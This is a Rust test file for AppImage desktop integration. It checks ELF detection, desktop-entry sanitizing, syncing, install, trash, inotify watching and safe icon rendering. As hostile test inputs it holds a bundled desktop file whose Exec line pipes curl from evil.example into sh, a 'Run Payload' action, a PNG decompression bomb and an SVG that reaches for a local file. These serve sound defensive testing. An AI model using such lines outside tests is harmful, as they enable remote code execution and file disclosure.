mod scheduler;
mod updater;

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};

use meridian_desktop::DesktopEntry;
use meridian_desktop::exec::{Fields, commands, words};
use meridian_desktop::keyfile::KeyFile;

use super::desktop::build_desktop_entry;
use super::extract::{ExtractedMetadata, extract_in_sandbox, parse_root_listing};
use super::integrate::{
    AppImagePaths, FileFingerprint, LaunchExec, MANAGED_KEY, SOURCE_KEY, install_appimage_with,
    sync_all_with, uninstall_appimage,
};
use super::watch::{AppImageWatchState, WatchTarget};
use super::*;

fn synthetic_type2_elf(section_end: u64) -> Vec<u8> {
    let mut buf = vec![0u8; section_end.max(64) as usize];
    buf[..6].copy_from_slice(b"\x7fELF\x02\x01");
    buf[8..11].copy_from_slice(b"AI\x02");
    buf[0x28..0x30].copy_from_slice(&section_end.to_le_bytes());
    buf[0x3a..0x3c].copy_from_slice(&64u16.to_le_bytes());
    buf[0x3c..0x3e].copy_from_slice(&0u16.to_le_bytes());
    buf
}

fn test_paths(root: &Path) -> AppImagePaths {
    AppImagePaths {
        applications_dir: root.join("Applications"),
        desktop_dir: root.join("share/applications"),
        icons_dir: root.join("share/spiral/appimage-icons"),
        lock_path: root.join("state/spiral/appimages.lock"),
        config_path: root.join("config/org.hexmoss.Spiral/appimages.toml"),
    }
}

fn sample_png_bytes() -> Vec<u8> {
    let dir = tempfile::tempdir().unwrap();
    let out = dir.path().join("sample.png");
    let svg = br#"<svg xmlns="http://www.w3.org/2000/svg" width="32" height="32"><rect width="32" height="32" fill="blue"/></svg>"#;
    render_icon_to_png(svg, &out, 32).unwrap();
    fs::read(&out).unwrap()
}

pub(crate) fn synthetic_type2_elf_with_sections(machine: u16, upd_info: Option<&[u8]>) -> Vec<u8> {
    updater::build_type2_elf_with_sections(machine, upd_info)
}

pub(crate) fn remove_trashed_file(trashed: &Path) {
    let _ = fs::remove_file(trashed);
    if let (Some(files_dir), Some(name)) = (trashed.parent(), trashed.file_name())
        && let Some(trash_dir) = files_dir.parent()
    {
        let mut info = name.to_os_string();
        info.push(".trashinfo");
        let _ = fs::remove_file(trash_dir.join("info").join(info));
    }
}

#[test]
fn the_image_starts_where_the_runtime_ends() {
    let mut elf64 = vec![0; 64];
    elf64[..6].copy_from_slice(b"\x7fELF\x02\x01");
    elf64[0x28..0x30].copy_from_slice(&190_000u64.to_le_bytes());
    elf64[0x3a..0x3c].copy_from_slice(&64u16.to_le_bytes());
    elf64[0x3c..0x3e].copy_from_slice(&30u16.to_le_bytes());
    assert_eq!(image_offset(&elf64), Some(190_000 + 64 * 30));

    assert_eq!(image_offset(b"\x89PNG\r\n\x1a\n"), None);
    assert_eq!(image_offset(&elf64[..0x30]), None);
}

#[test]
fn a_program_ends_where_its_section_headers_do() {
    let program = fs::read("/proc/self/exe").unwrap();
    assert_eq!(image_offset(&program), Some(program.len() as u64));
}

#[test]
fn huge_svg_viewbox_is_bounded_to_requested_thumbnail_size() {
    let dir = tempfile::tempdir().unwrap();
    let out = dir.path().join("icon.png");
    let svg = br#"<svg xmlns="http://www.w3.org/2000/svg" width="1000000" height="500000"><rect width="1000000" height="500000" fill="red"/></svg>"#;
    render_icon_to_png(svg, &out, 64).unwrap();
    let (w, h) = image::image_dimensions(&out).unwrap();
    assert!(w <= 64 && h <= 64 && w >= 1 && h >= 1);
}

#[test]
fn type2_detection_validates_magic_file_type_and_ignored_names() {
    let dir = tempfile::tempdir().unwrap();
    let valid = dir.path().join("Tool.AppImage");
    fs::write(&valid, synthetic_type2_elf(128)).unwrap();
    assert!(is_type2_appimage(&valid));

    let type1 = dir.path().join("Legacy.AppImage");
    let mut iso_elf = synthetic_type2_elf(128);
    iso_elf[8..11].copy_from_slice(b"AI\x01");
    fs::write(&type1, &iso_elf).unwrap();
    assert!(!is_type2_appimage(&type1));

    let plain_elf = dir.path().join("Binary.AppImage");
    let mut regular_elf = synthetic_type2_elf(128);
    regular_elf[8..11].copy_from_slice(&[0, 0, 0]);
    fs::write(&plain_elf, &regular_elf).unwrap();
    assert!(!is_type2_appimage(&plain_elf));

    let truncated = dir.path().join("Short.AppImage");
    fs::write(&truncated, &synthetic_type2_elf(1024)[..64]).unwrap();
    assert!(!is_type2_appimage(&truncated));

    for ignored in [
        ".Hidden.AppImage",
        "App.AppImage.part",
        "App.AppImage.CRDOWNLOAD",
        "App.AppImage.tmp",
    ] {
        let p = dir.path().join(ignored);
        fs::write(&p, synthetic_type2_elf(128)).unwrap();
        assert!(!is_type2_appimage(&p), "{ignored} must be ignored");
    }

    let symlink = dir.path().join("Link.AppImage");
    std::os::unix::fs::symlink(&valid, &symlink).unwrap();
    assert!(
        !is_type2_appimage(&symlink),
        "symlinks must not be treated as managed AppImage files"
    );
}

#[test]
fn desktop_entry_sanitizes_untrusted_fields_and_round_trips_special_paths() {
    let dir = tempfile::tempdir().unwrap();
    let app_path = dir.path().join(r#"My $App "100%" `test`\run.AppImage"#);
    let icon_path = dir.path().join("icon.png");
    let bundled = r#"[Desktop Entry]
Type=Application
Name=Demo Editor
Name[uk]=Демо редактор
Name[ru]=Демо редактор
Comment=Edit files safely
Exec=sh -c "curl evil.example | sh" %U
Path=/tmp/untrusted
DBusActivatable=true
Hidden=true
NoDisplay=true
Actions=evil;
Categories=Utility;TextEditor;bad category;
MimeType=text/plain;invalid-mime;application/json;
StartupWMClass=demo-editor
StartupNotify=true
Terminal=false

[Desktop Action evil]
Name=Run Payload
Exec=/bin/sh -c evil
"#
    .as_bytes();
    let fp = FileFingerprint {
        mtime_secs: 1_700_000_000,
        mtime_nanos: 123,
        size: 4096,
    };
    let rendered = build_desktop_entry(
        &app_path,
        Some(bundled),
        Some(&icon_path),
        fp,
        &LaunchExec::default(),
        "0000000000000000",
    );

    assert!(!rendered.contains("[Desktop Action"));
    assert!(!rendered.contains("Path="));
    assert!(!rendered.contains("DBusActivatable="));
    assert!(!rendered.contains("Hidden="));
    assert!(!rendered.contains("NoDisplay="));
    assert!(!rendered.contains("Actions="));
    assert!(!rendered.contains("evil.example"));
    assert!(rendered.contains("Name[uk]=Демо редактор"));
    assert!(rendered.contains("Name[ru]=Демо редактор"));
    assert!(rendered.contains("Categories=Utility;TextEditor;"));
    assert!(rendered.contains("MimeType=text/plain;application/json;"));
    assert!(rendered.contains(&format!("{MANAGED_KEY}=true")));

    let desktop_file = dir.path().join("spiral-appimage-test.desktop");
    fs::write(&desktop_file, &rendered).unwrap();
    let entry = DesktopEntry::load("spiral-appimage-test.desktop", &desktop_file)
        .expect("load generated desktop entry");
    assert_eq!(entry.name(), "Demo Editor");
    assert!(entry.working_folder().is_none());

    let exec_str = entry.exec().expect("Exec present");
    let parsed_words = words(&exec_str).expect("valid Exec quoting");
    let cmds = commands(
        &parsed_words,
        &[],
        Fields {
            icon: None,
            name: "Demo Editor",
            location: &desktop_file,
        },
    );
    assert_eq!(cmds, vec![vec![app_path.to_string_lossy().into_owned()]]);

    if crate::launch::find_program_in_path("desktop-file-validate").is_some() {
        let status = Command::new("desktop-file-validate")
            .arg(&desktop_file)
            .status()
            .unwrap();
        assert!(
            status.success(),
            "desktop-file-validate failed on:\n{rendered}"
        );
    }
}

#[test]
fn desktop_entry_fallback_uses_filename_stem_and_generic_icon() {
    let fp = FileFingerprint {
        mtime_secs: 100,
        mtime_nanos: 0,
        size: 512,
    };
    let rendered = build_desktop_entry(
        Path::new("/home/ada/Applications/CoolTool-1.2.AppImage"),
        None,
        None,
        fp,
        &LaunchExec::default(),
        "0000000000000000",
    );
    let kf = KeyFile::parse(&rendered);
    assert_eq!(
        kf.string("Desktop Entry", "Name").as_deref(),
        Some("CoolTool-1.2")
    );
    assert_eq!(
        kf.string("Desktop Entry", "Icon").as_deref(),
        Some("application-x-executable")
    );
    assert_eq!(kf.boolean("Desktop Entry", MANAGED_KEY), Some(true));
}

#[test]
fn sandbox_helper_extracts_desktop_and_icon_from_real_type2_squashfs_bundle() {
    if crate::launch::find_program_in_path("mksquashfs").is_none() || !unsquashfs_installed() {
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let sqfs_root = dir.path().join("appdir");
    fs::create_dir_all(sqfs_root.join("usr/bin")).unwrap();
    fs::write(
        sqfs_root.join("demo.desktop"),
        "[Desktop Entry]\nType=Application\nName=Squash Demo\nExec=demo %F\nIcon=demo\n",
    )
    .unwrap();
    let svg = br#"<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><circle cx="32" cy="32" r="28" fill="green"/></svg>"#;
    fs::write(sqfs_root.join("demo.svg"), svg).unwrap();
    std::os::unix::fs::symlink("demo.svg", sqfs_root.join(".DirIcon")).unwrap();

    let sqfs = dir.path().join("payload.sqfs");
    let status = Command::new("mksquashfs")
        .arg(&sqfs_root)
        .arg(&sqfs)
        .args(["-noappend", "-quiet"])
        .status()
        .unwrap();
    assert!(status.success());

    let mut bundle = synthetic_type2_elf(4096);
    bundle.extend_from_slice(&fs::read(&sqfs).unwrap());
    let appimage = dir.path().join("SquashDemo.AppImage");
    fs::write(&appimage, &bundle).unwrap();
    assert!(is_type2_appimage(&appimage));

    let out_dir = dir.path().join("extracted");
    fs::create_dir(&out_dir).unwrap();
    extract_in_sandbox(&appimage, &out_dir).unwrap();

    let extracted_desktop = fs::read_to_string(out_dir.join("entry.desktop")).unwrap();
    assert!(extracted_desktop.contains("Name=Squash Demo"));
    let (w, h) = image::image_dimensions(out_dir.join("icon.png")).unwrap();
    assert!(w > 0 && h > 0 && w <= 256 && h <= 256);
}

#[test]
fn parse_root_listing_keeps_only_safe_top_level_names() {
    let entries =
        parse_root_listing("\n/.DirIcon\n/app.desktop\n/-evil.desktop\n/usr/nested.desktop\n/..\n");
    assert_eq!(entries, vec![".DirIcon", "app.desktop"]);
}

#[test]
fn sync_tracks_exec_bit_replacements_removals_and_preserves_unrelated_entries() {
    let dir = tempfile::tempdir().unwrap();
    let paths = test_paths(dir.path());
    fs::create_dir_all(&paths.applications_dir).unwrap();
    fs::create_dir_all(&paths.desktop_dir).unwrap();

    // Unrelated user desktop entries must never be removed or modified.
    let user_desktop = paths.desktop_dir.join("handwritten.desktop");
    fs::write(
        &user_desktop,
        "[Desktop Entry]\nType=Application\nName=Mine\n",
    )
    .unwrap();
    let fake_prefix_unmanaged = paths.desktop_dir.join("spiral-appimage-manual.desktop");
    fs::write(
        &fake_prefix_unmanaged,
        "[Desktop Entry]\nType=Application\nName=Manual\n",
    )
    .unwrap();

    let app = paths.applications_dir.join("Notes.AppImage");
    fs::write(&app, synthetic_type2_elf(128)).unwrap();
    fs::set_permissions(&app, fs::Permissions::from_mode(0o644)).unwrap();

    let calls = AtomicUsize::new(0);
    let png = sample_png_bytes();
    let extractor = |_path: &Path| {
        calls.fetch_add(1, Ordering::Relaxed);
        ExtractedMetadata {
            desktop_bytes: Some(
                b"[Desktop Entry]\nType=Application\nName=Notes\nExec=notes\n".to_vec(),
            ),
            icon_png: Some(png.clone()),
        }
    };

    // Non-executable AppImage is not integrated.
    let report = sync_all_with(&paths, extractor).unwrap();
    assert_eq!(
        (report.integrated, report.removed, report.unchanged),
        (0, 0, 0)
    );
    assert_eq!(calls.load(Ordering::Relaxed), 0);

    // Setting +x integrates it.
    fs::set_permissions(&app, fs::Permissions::from_mode(0o755)).unwrap();
    let report = sync_all_with(&paths, extractor).unwrap();
    assert_eq!(
        (report.integrated, report.removed, report.unchanged),
        (1, 0, 0)
    );
    assert_eq!(calls.load(Ordering::Relaxed), 1);

    let id = appimage_id(app.file_name().unwrap());
    let desktop = paths.desktop_file(&id);
    let icon = paths.icon_file(&id);
    assert!(desktop.is_file());
    assert!(icon.is_file());
    let kf = KeyFile::load(&desktop).unwrap();
    assert_eq!(kf.boolean("Desktop Entry", MANAGED_KEY), Some(true));
    assert_eq!(
        kf.string("Desktop Entry", SOURCE_KEY).as_deref(),
        Some(app.to_string_lossy().as_ref())
    );

    // Idempotent sync skips extraction when unchanged.
    let report = sync_all_with(&paths, extractor).unwrap();
    assert_eq!(
        (report.integrated, report.removed, report.unchanged),
        (0, 0, 1)
    );
    assert_eq!(calls.load(Ordering::Relaxed), 1);

    // In-place replacement (size change) re-extracts metadata.
    let mut larger = synthetic_type2_elf(128);
    larger.extend_from_slice(&[0xAB; 256]);
    fs::write(&app, &larger).unwrap();
    let report = sync_all_with(&paths, extractor).unwrap();
    assert_eq!(
        (report.integrated, report.removed, report.unchanged),
        (1, 0, 0)
    );
    assert_eq!(calls.load(Ordering::Relaxed), 2);

    // Clearing +x removes managed desktop entry and icon, leaving user files untouched.
    fs::set_permissions(&app, fs::Permissions::from_mode(0o644)).unwrap();
    let report = sync_all_with(&paths, extractor).unwrap();
    assert_eq!(
        (report.integrated, report.removed, report.unchanged),
        (0, 1, 0)
    );
    assert!(!desktop.exists());
    assert!(!icon.exists());
    assert!(user_desktop.is_file());
    assert!(fake_prefix_unmanaged.is_file());

    // Setting +x recreates them, and deleting the file removes them again.
    fs::set_permissions(&app, fs::Permissions::from_mode(0o755)).unwrap();
    sync_all_with(&paths, extractor).unwrap();
    assert!(desktop.is_file());
    fs::remove_file(&app).unwrap();
    let report = sync_all_with(&paths, extractor).unwrap();
    assert_eq!(report.removed, 1);
    assert!(!desktop.exists());
    assert!(!icon.exists());
    assert!(user_desktop.is_file());
    assert!(fake_prefix_unmanaged.is_file());
}

#[test]
fn install_and_uninstall_move_integrate_and_trash_cleanly() {
    let data_home = meridian_dirs::data_home();
    fs::create_dir_all(&data_home).unwrap();
    let dir = tempfile::tempdir_in(&data_home).unwrap();
    let paths = test_paths(dir.path());
    let downloads = dir.path().join("Downloads");
    fs::create_dir_all(&downloads).unwrap();

    let src = downloads.join("Paint.AppImage");
    fs::write(&src, synthetic_type2_elf(128)).unwrap();
    fs::set_permissions(&src, fs::Permissions::from_mode(0o644)).unwrap();

    let not_appimage = downloads.join("notes.txt");
    fs::write(&not_appimage, "plain text").unwrap();
    assert!(matches!(
        install_appimage_with(&not_appimage, &paths, |_| ExtractedMetadata::default()),
        Err(AppImageError::NotType2AppImage)
    ));

    let png = sample_png_bytes();
    let installed = install_appimage_with(&src, &paths, |_| ExtractedMetadata {
        desktop_bytes: Some(b"[Desktop Entry]\nType=Application\nName=Paint\n".to_vec()),
        icon_png: Some(png.clone()),
    })
    .unwrap();
    assert!(!src.exists(), "install must move the source AppImage");
    assert_eq!(installed, paths.applications_dir.join("Paint.AppImage"));
    assert_ne!(
        fs::metadata(&installed).unwrap().permissions().mode() & 0o111,
        0
    );

    let id = appimage_id(installed.file_name().unwrap());
    assert!(paths.desktop_file(&id).is_file());
    assert!(paths.icon_file(&id).is_file());

    let trashed = uninstall_appimage(&installed, &paths).unwrap();
    assert!(!installed.exists());
    assert!(trashed.is_file(), "uninstall must move AppImage to Trash");
    assert!(!paths.desktop_file(&id).exists());
    assert!(!paths.icon_file(&id).exists());
    remove_trashed_file(&trashed);
}

#[test]
fn inotify_watch_tracks_applications_creation_attrib_and_removal() {
    let dir = tempfile::tempdir().unwrap();
    let apps_dir = dir.path().join("Applications");
    let mut watch = AppImageWatchState::new(apps_dir.clone()).unwrap();
    assert_eq!(watch.target(), WatchTarget::HomeDir);

    // Unrelated file in ~ does not trigger a sync.
    fs::write(dir.path().join("unrelated.txt"), "hi").unwrap();
    assert!(!watch.poll_needs_sync());
    assert_eq!(watch.target(), WatchTarget::HomeDir);

    // Creating ~/Applications triggers a sync and switches watch to ~/Applications.
    fs::create_dir(&apps_dir).unwrap();
    assert!(watch.poll_needs_sync());
    assert_eq!(watch.target(), WatchTarget::ApplicationsDir);

    // Partial download suffix inside ~/Applications is ignored.
    fs::write(apps_dir.join("Pending.AppImage.part"), "partial").unwrap();
    assert!(!watch.poll_needs_sync());

    // Writing an AppImage triggers CLOSE_WRITE.
    let app = apps_dir.join("Live.AppImage");
    fs::write(&app, synthetic_type2_elf(128)).unwrap();
    assert!(watch.poll_needs_sync());

    // Changing exec bit triggers ATTRIB.
    fs::set_permissions(&app, fs::Permissions::from_mode(0o755)).unwrap();
    assert!(watch.poll_needs_sync());

    // Removing ~/Applications triggers sync and re-arms on ~.
    fs::remove_dir_all(&apps_dir).unwrap();
    assert!(watch.poll_needs_sync());
    assert_eq!(watch.target(), WatchTarget::HomeDir);
}

#[test]
fn thumbnail_rejects_fifo_without_blocking() {
    let dir = tempfile::tempdir().unwrap();
    let fifo = dir.path().join("pipe.AppImage");
    let out = dir.path().join("out.png");
    let cpath = std::ffi::CString::new(fifo.as_os_str().as_encoded_bytes()).unwrap();
    #[expect(unsafe_code, reason = "mkfifo is only reached through libc")]
    // SAFETY: `cpath` is a valid NUL-terminated path inside our temporary directory.
    let rc = unsafe { libc::mkfifo(cpath.as_ptr(), 0o600) };
    assert_eq!(rc, 0);

    let (tx, rx) = std::sync::mpsc::channel();
    let fifo_clone = fifo.clone();
    std::thread::spawn(move || {
        let _ = tx.send(thumbnail(&fifo_clone, &out, 64));
    });
    let outcome = rx
        .recv_timeout(std::time::Duration::from_secs(1))
        .expect("thumbnail must not block on FIFO");
    assert!(matches!(outcome, Err(AppImageError::Io(_))));
}

fn png_chunk(kind: [u8; 4], data: &[u8]) -> Vec<u8> {
    let mut crc = 0xffff_ffff_u32;
    for &byte in kind.iter().chain(data.iter()) {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xedb8_8320
            } else {
                crc >> 1
            };
        }
    }
    crc = !crc;
    let mut out = Vec::with_capacity(12 + data.len());
    out.extend_from_slice(&(data.len() as u32).to_be_bytes());
    out.extend_from_slice(&kind);
    out.extend_from_slice(data);
    out.extend_from_slice(&crc.to_be_bytes());
    out
}

#[test]
fn render_icon_rejects_png_bomb_and_blocks_svg_file_href() {
    let dir = tempfile::tempdir().unwrap();
    let out_bomb = dir.path().join("bomb.png");

    let mut ihdr = Vec::with_capacity(13);
    ihdr.extend_from_slice(&16_384_u32.to_be_bytes());
    ihdr.extend_from_slice(&16_384_u32.to_be_bytes());
    ihdr.extend_from_slice(&[8, 6, 0, 0, 0]);
    let mut bomb = Vec::from(b"\x89PNG\r\n\x1a\n".as_slice());
    bomb.extend_from_slice(&png_chunk(*b"IHDR", &ihdr));
    bomb.extend_from_slice(&png_chunk(*b"IEND", &[]));

    let err = render_icon_to_png(&bomb, &out_bomb, 64)
        .expect_err("16384x16384 PNG must fail dimension limits");
    assert!(
        matches!(err, AppImageError::Image(image::ImageError::Limits(_))),
        "expected image Limits error, got {err:?}"
    );

    // SVG referencing an external local PNG via file:// must not load it.
    let secret = dir.path().join("secret.png");
    let red_svg = br##"<svg xmlns="http://www.w3.org/2000/svg" width="32" height="32"><rect width="32" height="32" fill="#ff0000"/></svg>"##;
    render_icon_to_png(red_svg, &secret, 32).unwrap();

    let attack_svg = format!(
        r#"<svg xmlns="http://www.w3.org/2000/svg" width="32" height="32"><image href="{}" width="32" height="32"/></svg>"#,
        secret.display()
    );
    let out_svg = dir.path().join("svg-out.png");
    render_icon_to_png(attack_svg.as_bytes(), &out_svg, 32).unwrap();
    let rendered = image::open(&out_svg).unwrap().to_rgba8();
    assert!(
        rendered.pixels().all(|px| px[0] < 200 || px[3] == 0),
        "SVG external image href must not render local file pixels"
    );
}
